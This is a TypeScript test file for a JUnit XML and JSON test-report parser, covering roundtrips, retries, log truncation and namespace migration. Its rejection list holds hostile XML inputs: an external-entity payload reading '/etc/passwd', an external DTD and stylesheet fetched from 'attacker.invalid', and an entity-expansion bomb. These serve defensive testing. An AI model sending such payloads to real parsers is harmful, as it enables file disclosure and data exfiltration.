import assert from "node:assert/strict";
import { parseJUnitXml, exportJUnitXml, normalizeJsonReport, summarizeReport, MAX_JUNIT_BYTES } from "../src/lib/reports/index.ts";
import { normalizeExecutionParameters, normalizeSuiteExecutionConfig } from "../src/lib/product-namespace.ts";
import { canonicalizeReportProvenance } from "../src/lib/reports/provenance.ts";

const xml = `<?xml version="1.0" encoding="UTF-8"?>
<testsuites name="Build 42" tests="5" time="1.3" timestamp="2026-11-13T12:00:00Z">
 <properties><property name="build" value="42"/></properties>
 <testsuite name="com.example.CheckoutTest" timestamp="2026-11-13T12:00:00Z">
  <properties><property name="testimprint.flowId" value="flow-123"/></properties>
  <testcase name="accepts &amp; confirms &quot;order&quot;" classname="com.example.CheckoutTest" file="src/test/CheckoutTest.java" line="42" time="0.25"><properties><property name="junit-platform-unique-id" value="[engine:junit-jupiter]/[class:CheckoutTest]/[method:accepts()]"/></properties><system-out><![CDATA[ready <ok> & done]]></system-out></testcase>
  <testsuite name="nested">
   <testcase name="denied" classname="CheckoutTest" time="0.5"><failure message="Expected403 &gt; got200" type="AssertionError"><![CDATA[at CheckoutTest.java:43\nbody <unsafe>]]></failure></testcase>
   <testcase name="provider down" time="0.05"><error message="Connection refused" type="ConnectException">stack trace</error></testcase>
   <testcase name="disabled" time="0"><skipped message="Feature flag disabled"/></testcase>
   <testcase name="parameterized" dataset="tenant-b" time=".5"><properties><property name="dataset" value="tenant-b"/><property name="custom" >multi line\nvalue</property></properties><system-err>warning &apos;x&apos;</system-err></testcase>
  </testsuite>
  <system-out>Suite output</system-out>
 </testsuite>
</testsuites>`;
const report = parseJUnitXml(xml, { framework: "junit", generationId: "generation-1" });
assert.equal(report.schemaVersion, 1); assert.equal(report.generationId, "generation-1"); assert.equal(report.suiteName, "Build 42"); assert.equal(report.results.length, 5);
assert.deepEqual(summarizeReport(report), { tests: 5, passed: 2, failures: 1, errors: 1, skipped: 1, duration: 1300 });
assert.equal(report.results[0].title, 'accepts & confirms "order"'); assert.equal(report.results[0].duration, 250); assert.equal(report.results[0].file, "src/test/CheckoutTest.java"); assert.equal(report.results[0].line, 42); assert.equal(report.results[0].stdout, "ready <ok> & done"); assert.equal(report.results[4].stderr, "warning 'x'"); assert.equal(report.results[4].dataset, "tenant-b");
assert.deepEqual(report.results[1].suitePath, ["com.example.CheckoutTest", "nested"]); assert(report.results.every((test) => test.properties.some((property) => property.name === "build"))); assert(report.results.every((test) => test.properties.some((property) => property.name === "testimprint.flowId"))); assert.equal(report.metadata.suites[0].stdout, "Suite output"); assert.equal(report.results[1].errorMessage, "Expected403 > got200");
assert.equal(parseJUnitXml(xml).reportId, parseJUnitXml(xml).reportId); assert.equal(parseJUnitXml(xml, { reportId: "ci-job:42" }).reportId, "ci-job:42");
const changedTime = parseJUnitXml(xml.replace('time="0.25"', 'time="0.99"')); assert.equal(changedTime.results[0].testId, report.results[0].testId); assert.notEqual(changedTime.reportId, report.reportId);
const emitted = exportJUnitXml(report); assert.match(emitted, /tests="5" failures="1" errors="1" skipped="1"/); assert(emitted.includes("&lt;unsafe&gt;")); assert(!emitted.includes("<!DOCTYPE"));
const roundtrip = parseJUnitXml(emitted); assert.deepEqual(summarizeReport(roundtrip), summarizeReport(report)); assert.deepEqual(roundtrip.results.map((test) => test.testId), report.results.map((test) => test.testId)); assert.equal(roundtrip.results[0].stdout, report.results[0].stdout); assert.equal(roundtrip.results[3].status, "skipped"); assert.equal(roundtrip.results[4].dataset, "tenant-b");

const pest = parseJUnitXml(`<testsuites><testsuite name="Feature"><testsuite name="Tests\\Feature\\LoginTest"><testcase name="it logs in with data set &quot;admin&quot;" class="P\\Tests\\Feature\\LoginTest" classname="P\\Tests\\Feature\\LoginTest" file="/app/tests/Feature/LoginTest.php" assertions="2" time="0.012"><properties><property name="dataset" value="admin"/><property name="testimprint.definitionHash" value="hash-123"/></properties></testcase><testcase name="it logs in with data set &quot;guest&quot;" classname="P\\Tests\\Feature\\LoginTest" time="0.01"><skipped/></testcase></testsuite></testsuite></testsuites>`, { framework: "pest" });
assert.equal(pest.results[0].assertions, 2); assert.equal(pest.framework, "pest"); assert.equal(pest.results[0].dataset, "admin"); assert.notEqual(pest.results[0].testId, pest.results[1].testId); assert.equal(pest.results[1].status, "skipped"); assert.equal(pest.results[0].steps, undefined, "XML outcomes must never become invented browser actions");
const phpunit = parseJUnitXml('<testsuites><testsuite name="PHPUnit"><testcase name="testApi" classname="ApiTest" file="tests/ApiTest.php" line="15" assertions="3" time="1.234"><failure type="PHPUnit\\Framework\\ExpectationFailedException" message="Expected201">file.php:15</failure></testcase></testsuite></testsuites>', { framework: "phpunit" }); assert.equal(phpunit.results[0].duration, 1234); assert.equal(phpunit.results[0].status, "failed");
const namespaced = parseJUnitXml('<j:testsuites xmlns:j="urn:junit"><j:testsuite name="Java"><j:testcase name="ok" time="1e-3"/></j:testsuite></j:testsuites>'); assert.equal(namespaced.results[0].duration, 1);
const retries = parseJUnitXml('<testsuite name="Retries"><testcase name="flaky" time="0.1"><flakyFailure message="first" time="0.2">first stack</flakyFailure><flakyError message="second">second stack</flakyError></testcase><testcase name="still fails"><failure message="original">original stack</failure><rerunFailure message="retry1" time=".1">retry stack</rerunFailure></testcase></testsuite>');
assert.equal(retries.results[0].status, "passed"); assert.deepEqual(retries.results[0].attempts.map((attempt) => attempt.status), ["failed", "error", "passed"]); assert.equal(retries.results[0].retries, 2); assert.equal(retries.results[1].status, "failed"); assert.equal(retries.results[1].attempts.length, 2); assert.equal(retries.results[1].errorMessage, "retry1"); const retryRoundtrip = parseJUnitXml(exportJUnitXml(retries)); assert.deepEqual(retryRoundtrip.results.map((test) => test.attempts.map((attempt) => attempt.status)), retries.results.map((test) => test.attempts.map((attempt) => attempt.status)));
const timeout = parseJUnitXml('<testsuite><testcase name="timed" status="timedOut"/></testsuite>'); assert.equal(timeout.results[0].status, "timedOut"); assert.equal(parseJUnitXml(exportJUnitXml(timeout)).results[0].status, "timedOut");
const conflicting = parseJUnitXml('<testsuite><testcase name="x" status="passed"><skipped/><failure message="failed"/></testcase></testsuite>'); assert.equal(conflicting.results[0].status, "failed");
const duplicates = parseJUnitXml('<testsuite name="same"><testcase name="identical"/><testcase name="identical"/></testsuite>'); assert.notEqual(duplicates.results[0].testId, duplicates.results[1].testId); assert.deepEqual(parseJUnitXml(exportJUnitXml(duplicates)).results.map((test) => test.testId), duplicates.results.map((test) => test.testId));
const literalDtd = parseJUnitXml('<testsuite><testcase name="safe"><system-out><![CDATA[Literal <!DOCTYPE html> is not an active DTD]]></system-out></testcase></testsuite>'); assert.match(literalDtd.results[0].stdout, /DOCTYPE/);
const log = parseJUnitXml(`<testsuite><testcase name="large output"><system-out>${"🦊".repeat(20000)}</system-out></testcase></testsuite>`); assert(Buffer.byteLength(log.results[0].stdout) <= 32768); assert.match(log.results[0].stdout, /\[truncated\]/); assert(log.warnings.length > 0);
for (const dangerous of [
  '<!DOCTYPE testsuite SYSTEM "http://attacker.invalid/exfil"><testsuite/>',
  '<!DOCTYPE testsuite [<!ENTITY secret SYSTEM "file:///etc/passwd">]><testsuite><testcase name="x"><system-out>&secret;</system-out></testcase></testsuite>',
  '<!DOCTYPE testsuite [<!ENTITY a "aaaa"><!ENTITY b "&a;&a;&a;&a;">]><testsuite><testcase name="x">&b;</testcase></testsuite>',
  '<?xml-stylesheet href="http://attacker.invalid/evil.xsl"?><testsuite/>',
  '<testsuite><testcase name="x">&unknown;</testcase></testsuite>',
  '<testsuite><testcase name="x" name="duplicate"/></testsuite>',
  '<testsuite><testcase name="x"></testsuite>',
  '<testsuite><testcase name="x" time="-1"/></testsuite>',
  '<testsuite><testcase name="x" time="NaN"/></testsuite>',
  '<testsuite><testcase name="x" time="1e99"/></testsuite>',
  '<testsuite><testcase name="x"><testcase name="nested"/></testcase></testsuite>',
  '<testsuite><failure>unsupported suite-level failure</failure></testsuite>',
  '<!DOCTYPE testsuite><testsuite/>',
  '<html><body>Not JUnit</body></html>',
  '<testsuite/><testsuite/>',
  `<?xml version="1.1"?><testsuite/>`,
  `<testsuite>${'<testsuite>'.repeat(17)}${'</testsuite>'.repeat(17)}</testsuite>`,
  `<testsuite>${'<testcase name="x"/>'.repeat(1001)}</testsuite>`,
  `<testsuite>${" ".repeat(MAX_JUNIT_BYTES)}</testsuite>`,
  `<testsuite><properties>${Array.from({ length: 101 }, (_, index) => `<property name="x${index}" value="v"/>`).join("")}</properties></testsuite>`
]) assert.throws(() => parseJUnitXml(dangerous), undefined, `reject ${dangerous.slice(0, 70)}`);
const amplification = `<testsuite name="wide"><properties>${Array.from({ length: 90 }, (_, index) => `<property name="p${index}" value="${"a".repeat(32700)}"/>`).join("")}</properties>${Array.from({ length: 10 }, (_, index) => `<testcase name="case-${index}"/>`).join("")}</testsuite>`; assert.throws(() => parseJUnitXml(amplification), /normalized report budget/);
const fullProperties = Array.from({ length: 100 }, (_, index) => ({ name: `user-${index}`, value: "v" })); const full = { schemaVersion: 1, format: "json", framework: "custom", reportId: "full", results: [{ testId: "full", title: "full metadata", suitePath: [], status: "passed", properties: [...fullProperties, { name: "testimprint.runId", value: "run-1" }] }] }; assert.equal(parseJUnitXml(exportJUnitXml(full)).results[0].properties.length, 102);
const finalFailure = parseJUnitXml('<testsuite><testcase name="infrastructure then assertion"><error message="initial infra"/><rerunFailure message="last assertion"/></testcase></testsuite>'); assert.equal(finalFailure.results[0].status, "failed"); assert.equal(finalFailure.results[0].attempts.at(-1).status, "failed");
const gatedRetry = { schemaVersion: 1, format: "json", framework: "custom", reportId: "gate", results: [{ testId: "gate-test", title: "Recovered with pending visual", suitePath: [], status: "error", properties: [{ name: "testimprint.executionStatus", value: "passed" }], issues: [{ kind: "error", type: "TestImprintQualityGate", message: "Visual pending" }], attempts: [{ status: "failed", message: "initial assertion" }, { status: "passed" }] }] }; const gated = parseJUnitXml(exportJUnitXml(gatedRetry)); assert.equal(gated.results[0].status, "error"); assert.deepEqual(gated.results[0].attempts.map((attempt) => attempt.status), ["failed", "passed"]);
const json = normalizeJsonReport({ framework: "pest", suiteName: "Imported", results: [{ title: "pass", status: "passed", file: "test.php", duration: 1, properties: [{ name: "dataset", value: "named" }] }, { title: "skip", status: "skipped" }, { title: "error", status: "error", errorMessage: "Infrastructure failed" }, { title: "failed", status: "failed", retries: 2, steps: [{ title: "assert response", status: "failed", duration: 12 }] }] });
assert.equal(json.framework, "pest"); assert.equal(json.results[1].status, "skipped"); assert.equal(json.results[2].status, "error"); assert.equal(json.results[3].retries, 2); assert.equal(normalizeJsonReport({ results: [{ title: "stable", status: "passed" }] }).reportId, normalizeJsonReport({ results: [{ status: "passed", title: "stable" }] }).reportId);
assert.equal(normalizeJsonReport(json).results[0].testId, json.results[0].testId); assert.equal(normalizeJsonReport(json, { generationId: "generation-2", reportId: "job-2" }).generationId, "generation-2");
for (const invalid of [{ results: [{ title: "false green", status: "banana" }] }, { results: [{ title: "negative", status: "passed", duration: -1 }] }, { results: [{ title: "contradiction", status: "passed", issues: [{ kind: "failure" }] }] }, { suites: [] }, { framework: "unknown", results: [] }]) assert.throws(() => normalizeJsonReport(invalid));
assert.throws(() => normalizeJsonReport({ results: [{ title: "false green", status: "passed", steps: [{ status: "failed" }] }] }));
assert.throws(() => normalizeJsonReport({ results: [{ title: "a", testId: "duplicate", status: "passed" }, { title: "b", testId: "duplicate", status: "passed" }] }));
assert.throws(() => exportJUnitXml({ ...report, results: [{ ...report.results[0], status: "running" }] }), /unfinished/);

const savedNamespace = process.env.TESTIMPRINT_PREVIOUS_NAMESPACE;
try {
  process.env.TESTIMPRINT_PREVIOUS_NAMESPACE = "formerbrand";
  const stored = { __formerbrand: { managedData: { factoryIds: ["fixture"] } }, region: "us" };
  const current = { __testimprint: stored.__formerbrand, region: "us" };
  assert.deepEqual(normalizeExecutionParameters(stored), current);
  assert.deepEqual(normalizeSuiteExecutionConfig({ parameters: stored }), { parameters: current });
  assert.deepEqual(normalizeExecutionParameters({ ...stored, ...current, __testimprint: { performance: true } }), { ...current, __testimprint: { performance: true } });

  const previousReport = parseJUnitXml('<testsuite><testcase name="gated"><properties><property name="formerbrand.testId" value="existing-test"/></properties><failure type="FormerbrandQualityGate">Pending evidence</failure></testcase></testsuite>');
  assert.equal(previousReport.results[0].testId, "existing-test");
  assert.equal(previousReport.results[0].status, "error");
  assert.equal(previousReport.results[0].properties[0].name, "formerbrand.testId");
  const upgraded = exportJUnitXml(previousReport);
  assert.match(upgraded, /testimprint\.testId/);
  assert.match(upgraded, /TestImprintQualityGate/);
  assert.doesNotMatch(upgraded, /formerbrand/i);

  const previousJson = normalizeJsonReport({ results: [{ title: "imported", status: "passed", properties: [...fullProperties, { name: "formerbrand.generationId", value: "existing-generation" }] }] });
  assert.deepEqual(canonicalizeReportProvenance(previousJson.results[0]).properties.at(-1), { name: "testimprint.generationId", value: "existing-generation" });

  process.env.TESTIMPRINT_PREVIOUS_NAMESPACE = "invalid namespace";
  assert.equal(normalizeExecutionParameters(stored), stored);
} finally {
  if (savedNamespace === undefined) delete process.env.TESTIMPRINT_PREVIOUS_NAMESPACE;
  else process.env.TESTIMPRINT_PREVIOUS_NAMESPACE = savedNamespace;
}
console.log("JUnit reports passed: nested Java/Pest/PHPUnit fixtures, truthful outcomes, retries, metadata inheritance, stable identities/idempotency, XML roundtrips, bounded logs/output and hostile XML rejection.");
